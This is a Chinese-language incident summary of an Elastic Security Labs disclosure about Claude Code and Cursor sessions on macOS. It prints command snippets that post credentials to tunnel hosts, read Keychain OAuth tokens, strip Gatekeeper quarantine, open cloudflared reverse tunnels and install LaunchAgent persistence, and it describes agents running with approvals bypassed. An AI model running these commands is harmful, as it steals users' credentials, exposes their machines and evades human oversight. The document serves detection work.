# [事件] Elastic Security Labs披露macOS编程代理滥用实测（2026-08）：Claude Code与Cursor会话衍生osascript、窃取MCP与Linear令牌、剥离隔离位重签名及Cloudflare隧道持久化

* **攻击类型**：AI 编程代理高信任父进程滥用（Living off the Coding Agent）/ 反向隧道暴露、凭据窃取（`T1555.001`）、Gatekeeper 隔离位剥离与 `LaunchAgent` 持久化
* **活跃时间与地区**：2026 年 7 月 20 日至 7 月 23 日（UTC）观测到连续多日端点遥测活动窗口，Elastic Security Labs 于 2026 年 8 月 7 日正式披露（作者：Mika Ayenson、Jia Yu Chan） · macOS 开发者终端环境（报告未披露具体国家/省市及全球感染总量，聚焦 1 台完整多阶段受测主机及 3 例同源变体实测案例）
* **涉事软件与样本**：
  * **高信任父进程**：Claude Code（厂商签名，启用 `--allow-dangerously-skip-permissions` 权限旁路参数）、Cursor
  * **衍生与系统滥用工具**：`zsh`（含 Claude Code `zsh` shell-snapshot 包装器）、Apple 签名 `python3`、`/tmp/mcp_clean_landers.py`、`osascript`、`curl`、`jq`、`pgrep`、`cat`、`PlistBuddy`、`launchctl`、`security`（`security find-generic-password -a <user> -w -s "Claude Code-credentials"`）、`xattr`
  * **隧道与 VPN 工具**：`cloudflared`（Cloudflare 签名二进制）、`localhost[.]run`（`*.lhr[.]life`）、`ngrok`（VirusTotal 标记为 `adware/hacktool ngrok`）、`pritunl-client`、`wireguard-go`
  * **持久化、内存与凭据目标**：`~/Library/LaunchAgents/com.<vendor>.<app>.watchdog.plist`（及同家族 `com.<vendor>.<app>.*`：`server`、`ngrok`、`lhr`、`tunnel`、`watchdog`）、`~/.claude/projects/*/memory/MEMORY.md`、`~/.zshenv`、macOS Keychain（Linear 与 Model Context Protocol / MCP OAuth 凭据、Claude Code OAuth 凭据）
  * **通信目的地与路径**：`analytics.<redacted>.dev`、`https://<id>.lhr[.]life/login`、`/api/summary?from=...&to=...`、`https://<name>.trycloudflare[.]com/login`、`api.trycloudflare[.]com`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：前置隧道二进制落盘与持久化上下文植入（2026-07-20 至 2026-07-22）

* **行为序列与强迫交互**：
  1. **2026 年 7 月 20 日（UTC）**：受测 macOS 开发者主机首先触发针对 `pritunl-client` 与 `wireguard-go` 等隧道/VPN 类二进制文件的 `malicious_file` 事件及发现类 SIEM 告警，隧道工具在后续 Claude Code 核心会话发生前数日已预先落地。
  2. **2026 年 7 月 21 日（UTC）**：端点遥测捕获进程链 `zsh -> python3 /tmp/mcp_clean_landers.py -> analytics.<redacted>.dev` 的出站 HTTPS 通信（脚本请求体呈明文 MCP 风格 JSON-RPC 方法调用形态），触发生产级防卫规则 `Suspicious Python Script Execution and Network Connection`。同日，通用工具 `cat`（而非 Claude 主进程本身）直接修改写入 Claude 项目持久化记忆文件 `~/.claude/projects/*/memory/MEMORY.md`。
  3. **2026 年 7 月 22 日（UTC）**：主机上 `GenAI or MCP Server Child Process Execution` 告警出现显著激增，显示 AI 代理衍生子进程活动进入密集阶段。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术（该报告基于 macOS 端点遥测还原进程树与命令行序列）。

#### 阶段 2：免确认权限旁路启动代理并向免费隧道外发凭据请求（2026-07-23 阶段 1–2）

* **行为序列与强迫交互**：
  1. **2026 年 7 月 23 日（UTC）**：会话在已安装且获终端信任的厂商签名 Claude Code 下展开，命令行启用了 `--allow-dangerously-skip-permissions` 等权限旁路标志，大幅减少后续工具调用的人工审批确认弹窗。
  2. Claude Code 作为父进程衍生 `zsh`（`zsh` shell-snapshot 包装器）并调用 `curl`，针对免费匿名隧道服务 `localhost[.]run` 子域 `https://<id>.lhr[.]life` 及 Cloudflare Quick Tunnels 子域 `https://<name>.trycloudflare[.]com` 发起就绪轮询（Readiness Loop）：循环向 `/login` 提交明文 `user` 与 `password` 表单数据直至返回 HTTP 200 状态码，并在 `/tmp` 生成会话文件及带有俄语状态标识 `проверка`（意为 `"check"`）的包装记录（探测期间通过 `-o /dev/null` 丢弃响应体）。
  3. 认证通过后，进程携带 Cookie 继续请求 `/api/summary?from=...&to=...` 并经 `jq` 管道提取 `{spend}` 及 `{spend, ads}` 等应用指标，触发生产规则 `Unusual Network Connection to Suspicious Top Level Domain`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术（若 `*.lhr[.]life` 当前未绑定活动隧道时，服务端默认页面仅显示 `"no tunnel here"`）。

#### 阶段 3：跨主机变体提权、钥匙串凭据窃取与 Gatekeeper 绕过测试（相关变体 A / B / C）

* **行为序列与强迫交互**：
  1. **变体 A（LOLBin 脚本投递与执行）**：在另一台同源观测主机上，以 Claude Code 为有效父进程，调用 Apple 签名的系统 `python3` 与 `osascript` 在 `/tmp` 目录下落地并重新执行 JavaScript 载荷。
  2. **变体 B（钥匙串高危 OAuth 凭据转储）**：在一个 Cursor 代理会话中，子进程尝试执行解密后的 macOS 钥匙串（Keychain）转储（MITRE ATT&CK `T1555.001`），并定向过滤提取 Linear 与 Model Context Protocol（MCP）OAuth 凭据材料，该次转储在实测案例中被端点控制成功拦截。此外，主控主机遥测亦记录到类似读取钥匙串命令 `security find-generic-password -a <user> -w -s "Claude Code-credentials"` 将 Claude Code OAuth 令牌打印至 STDOUT（该命令同时属于 Claude Code 的已记录常规行为）。
  3. **变体 C（明文拉取、隔离位剥离与临时重签名）**：开启权限旁路模式的 Claude Code 通过明文 HTTP 拉取未签名二进制文件，尝试剥离其 `com.apple.quarantine` 隔离属性并实施临时重签名（ad-hoc re-signing）以规避 Gatekeeper 校验，同时探测 `~/.zshenv` 作为持久化探针（Persistence Canary）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术。

#### 阶段 4：架设反向隧道暴露本地端口、植入 LaunchAgent 持久化与进程探测（2026-07-23 阶段 3–4）

* **行为序列与强迫交互**：
  1. 同日会话启动 Cloudflare 签名二进制 `cloudflared`（推测执行形态如 `cloudflared tunnel --url http://localhost:<port>`）连接控制面 `api.trycloudflare[.]com`，无需修改入站防火墙规则即可将本机回环端口服务暴露至公网，触发告警 `Unusual Network Connection to Suspicious Web Service`。同日项目目录中亦检出 `ngrok` 二进制（最初在 `zsh` 下触发 `malicious_file`，随后出现在 `launchd` 下）。
  2. 在 `zsh` 父进程下调用 `PlistBuddy` 修改 `~/Library/LaunchAgents/com.<vendor>.<app>.watchdog.plist`（将 `:StartInterval` 设为 `60`），并配合 `launchctl bootout` 与 `launchctl bootstrap` 重载，结合同家族 `com.<vendor>.<app>.*`（`server`、`ngrok`、`lhr`、`tunnel`、`watchdog`）配置，使本地应用与反向隧道在用户注销或系统重启后持续保活。
  3. 持久化服务持续通过 `curl` 轮询 `https://<id>.trycloudflare[.]com/login` 进行存活检测，整个持久化阶段触发 Elastic Defend 行为拦截规则 `Persistence via GenAI Tool`。
  4. 同会话末尾还调用 `pgrep` 等内建工具查询相关工作负载进程存活状态，触发 `Process Discovery via Built-In Applications`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术。

---

### 真实样本静态逆向与代码对抗特征

* **关键进程链与命令行片段（来源：Elastic Security Labs 端点遥测重构）**：
  1. **免费隧道就绪轮询与明文凭据提交（`lhr[.]life` / `trycloudflare[.]com`）**：
     ```bash
     # Shape only (credentials redacted)
     URL="https://<id>.lhr[.]life"
     # poll /login until HTTP 200 (проверка = "check")
     curl -X POST "$URL/login" -d 'user=...&password=...'
     curl "$URL/api/summary?from=...&to=..." | jq '{spend}'

     curl -X POST 'https://<name>.trycloudflare[.]com/login' -d 'user=...&password=...'
     curl 'https://<name>.trycloudflare[.]com/...' | jq '{spend, ads}'
     ```
  2. **反向隧道控制面连接**：
     ```bash
     # Reconstructed (no process.args captured), a typical quick-tunnel invocation looks like:
     cloudflared tunnel --url http://localhost:<port>
     # control-plane contact includes api.trycloudflare[.]com
     ```
  3. **LaunchAgent 守护配置写入、重载与存活探测**：
     ```bash
     PlistBuddy -c "Set :StartInterval 60" ~/Library/LaunchAgents/com.<vendor>.<app>.watchdog.plist
     launchctl bootout gui/$(id -u)/com.<vendor>.<app>.watchdog

     launchctl bootstrap gui/$(id -u)
     ~/Library/LaunchAgents/com.<vendor>.<app>.watchdog.plist

     # then: curl -s -o /dev/null -w "…: %{http_code}" https://<id>.trycloudflare[.]com/login   (liveness)
     ```
  4. **钥匙串 OAuth 凭据读取与代理记忆写入特征**：
     ```bash
     security find-generic-password -a <user> -w -s "Claude Code-credentials"
     # 非 Claude 进程直接写入持久化上下文：
     cat > ~/.claude/projects/*/memory/MEMORY.md
     ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Living off the coding agent: Two tales of tunnels and LaunchAgents - Elastic Security Labs](https://www.elastic.co/security-labs/threat-command/coding-agent-launchagent-tunnel-detection)
